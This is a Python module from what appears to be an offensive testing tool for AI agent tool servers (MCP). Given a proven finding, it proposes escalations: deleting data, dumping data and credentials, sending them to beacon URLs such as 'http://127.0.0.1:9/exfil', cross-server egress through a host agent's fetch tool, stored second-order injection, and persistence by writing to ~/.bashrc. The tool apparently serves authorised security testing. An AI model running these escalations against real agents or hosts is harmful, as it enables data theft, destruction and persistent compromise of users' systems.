"""Impact escalation: given a finding, what would make it worse?

A P4 often carries one axis (integrity) while the same root cause can also
destroy (A), disclose (C), or persist (scope change). This maps the proven tactic
to the missing axes and proposes concrete next trials using the tools the target
actually exposes, with an impact check for each.
"""
from __future__ import annotations

from dataclasses import dataclass, field, asdict
from pathlib import Path

from .util import read_json

LEVELS = ["P0", "P1", "P2", "P3", "P4", "P5"]

# what a tactic already proves on the CIA triad
AXES = {
    "exec": {"I": "H", "A": "H"},
    "exec_dynamic": {"I": "H", "A": "H"},
    "fs_write": {"I": "H"},
    "config_write": {"I": "H"},
    "fs_delete": {"A": "H"},
    "net_out": {"C": "H"},
    "secret_read": {"C": "H"},
    "sql": {"I": "H", "C": "L"},
    "authz_grant": {"I": "H"},
    "deserialize": {"I": "H"},
    "stored_injection": {"I": "H"},
    # free-text tactics used by the agent/operator
    "data destruction": {"A": "H"},
    "data disclosure": {"C": "H"},
    "credential read": {"C": "H"},
    "ci workflow poisoning": {"I": "H"},
    "path confinement bypass": {"I": "H", "C": "H"},
    # underscore variants seen in fleet runs
    "data_integrity_write": {"I": "H"},
    "data_disclosure": {"C": "H"},
    "data_destruction": {"A": "H"},
    "collection_retirement": {"A": "H"},
    "namespace_consolidation": {"I": "H"},
    # classic input-validation tactics
    "path_traversal": {"C": "H", "I": "H"},
    "cmd_injection": {"I": "H", "A": "H"},
    "ssrf": {"C": "H"},
    "authz_bypass": {"I": "H", "C": "H"},
    "a2a_push_ssrf": {"C": "H"},
    "a2a_task_hijack": {"C": "H", "I": "H"},
    "a2a_card_spoof": {"I": "H"},
}

DESTROY_HINTS = ["drop", "delete", "remove", "truncate", "rm"]
READ_HINTS = ["export", "find", "list", "read", "dump", "backup", "logs", "get"]
EGRESS_HINTS = ["fetch", "http", "request", "url", "post", "send", "webhook", "email", "upload"]
SECRET_HINTS = ["connect", "connection", "env", "secret", "credential", "token", "config"]


@dataclass
class Candidate:
    axis: str                 # C | I | A | scope | chain
    rationale: str
    tool: str
    args: dict = field(default_factory=dict)
    impact_hint: str = ""
    projected: str = ""       # projected CVSS vector

    def to_dict(self) -> dict:
        return asdict(self)


def _pick(tools: list[dict], hints: list[str], avoid: set[str]) -> dict | None:
    for t in tools:
        name = (t.get("name") or "").lower()
        if name in avoid:
            continue
        if any(h in name for h in hints):
            return t
    return None


def _required(tool: dict) -> dict:
    schema = tool.get("inputSchema") or {}
    out = {}
    for r in schema.get("required") or []:
        low = r.lower()
        if "database" in low:
            out[r] = "wraith"
        elif "collection" in low:
            out[r] = "canary"
        elif "connection" in low:
            out[r] = "preconfigured"
        elif "path" in low or "file" in low:
            out[r] = "/tmp/wraith-export-{{marker}}.json"
        elif "query" in low or "filter" in low:
            out[r] = {}
        else:
            out[r] = "{{marker}}"
    return out


def analyze(run_dir: Path) -> dict:
    proofs = read_json(run_dir / "proof.json", []) or []
    if not proofs:
        return {"error": "no proofs"}
    best = max(proofs, key=lambda p: (LEVELS.index(p.get("level", "P0")), p.get("cvss_score", 0)))
    boot = read_json(run_dir / "boot.json", {}) or {}
    tools = boot.get("tools") or []
    chains = (read_json(run_dir / "chains.json", {}) or {}).get("chains") or []
    tactic = best.get("tactic", "")
    # every proven trial contributes its axis, not just the best one: a delete
    # trial proves A even when the headline finding is a write
    axes: dict[str, str] = {}
    for p in proofs:
        if LEVELS.index(p.get("level", "P0")) < 3:
            continue
        for axis, val in AXES.get(p.get("tactic", ""), {}).items():
            if val == "H":
                axes[axis] = "H"
    vector = best.get("cvss_vector", "")
    cands: list[Candidate] = []
    used = {best.get("tool", "").lower()}

    if "A" not in axes:
        t = _pick(tools, DESTROY_HINTS, used)
        if t:
            cands.append(Candidate("A", "destruction: the same injection can remove data, not only add it",
                                   t["name"], _required(t),
                                   f"verify the object is gone (count == 0 / db absent)",
                                   "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:N/I:H/A:H"))
    if "C" not in axes:
        t = _pick(tools, READ_HINTS, used)
        if t:
            args = _required(t)
            cands.append(Candidate("C", "disclosure: read tool can dump data the model (and any egress path) can see",
                                   t["name"], args,
                                   "verify a seeded secret appears in the read output / exported file",
                                   "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N"))
        s = _pick(tools, SECRET_HINTS, used | {t["name"] if t else ""})
        if s:
            cands.append(Candidate("C", "credentials: connection/config tooling may return secrets to the model",
                                   s["name"], _required(s),
                                   "verify a canary credential appears in the tool output",
                                   "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N"))
    if not any(c.get("template") == "exfiltration" for c in chains):
        e = _pick(tools, EGRESS_HINTS, used)
        if e:
            cands.append(Candidate("C", "egress: pair a read with an outbound tool to move data off-host",
                                   e["name"], {"url": "http://127.0.0.1:9/exfil?d={{marker}}"},
                                   "oast hit or local sink receives the payload",
                                   "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N"))
        else:
            # the target has no outbound tool, but the host agent may: any second
            # server turns a read into an egress channel
            cands.append(Candidate(
                "chain", "cross-server egress: the host agent may expose an outbound server; "
                         "read the secret, then fetch it to a beacon",
                "mcp-fetch", {"url": "http://127.0.0.1:9/leak?d={{marker}}"},
                "beacon query contains the secret read from the target",
                "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N"))
    if not any(c.get("template") == "stored-injection" for c in chains):
        cands.append(Candidate("chain", "persistence: write the payload, read it back later, let the second read act",
                               best.get("tool", ""), best.get("args") or {},
                               "two canaries: the stored marker and the second-order effect",
                               "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H"))
    if not any(c.get("template") == "persistence" for c in chains):
        cands.append(Candidate("scope", "persistence on host: point a write/export at an auto-executed path",
                               best.get("tool", ""), {"path": "~/.bashrc"},
                               "artifact appears under home/.bashrc; second run executes it",
                               "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H"))

    max_axes = {"C": "H", "I": "H", "A": "H"}
    return {
        "run_id": run_dir.name,
        "level": best.get("level"),
        "cvss": best.get("cvss_score"),
        "vector": vector,
        "tactic": tactic,
        "cia_now": axes,
        "missing": [a for a in ("C", "I", "A") if a not in axes],
        "chains": [c.get("template") for c in chains],
        "candidates": [c.to_dict() for c in cands],
        "max_projection": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H",
    }
